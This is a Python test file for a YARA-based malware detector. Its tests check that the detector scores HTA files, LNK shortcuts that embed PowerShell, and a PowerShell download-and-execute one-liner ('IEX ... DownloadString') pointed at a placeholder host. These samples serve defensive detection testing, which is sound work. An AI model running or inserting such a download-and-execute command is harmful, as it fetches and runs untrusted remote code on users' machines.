import re
from pathlib import Path

from centinela.detectores.yara_reglas import CARPETA_REGLAS, analizar_yara


def test_regla_hta():
    hallazgos = analizar_yara("a.hta", b"<HTA:APPLICATION id=x><script>x</script>", "texto")
    assert [h.puntos for h in hallazgos] == [30]
    assert "HTA" in hallazgos[0].motivo


def test_descarga_y_ejecuta():
    datos = b"IEX (New-Object Net.WebClient).DownloadString('http://x')"
    assert 30 in [h.puntos for h in analizar_yara("a.ps1", datos, "texto")]


def test_lnk_con_powershell():
    datos = bytes.fromhex("4c0000000114020000000000c000000000000046") + "powershell.exe".encode("utf-16-le")
    assert [h.puntos for h in analizar_yara("a.lnk", datos, "lnk")] == [40]


def test_sin_coincidencias():
    assert analizar_yara("a.txt", b"hola", "texto") == []


def test_todas_las_reglas_tienen_meta():
    for archivo in Path(CARPETA_REGLAS).glob("*.yar"):
        bloques = re.split(r"^rule\s+", archivo.read_text(encoding="utf-8"), flags=re.M)[1:]
        assert bloques, archivo
        for bloque in bloques:
            assert re.search(r"puntos\s*=\s*\d+", bloque), bloque[:40]
            assert re.search(r'descripcion\s*=\s*"', bloque), bloque[:40]
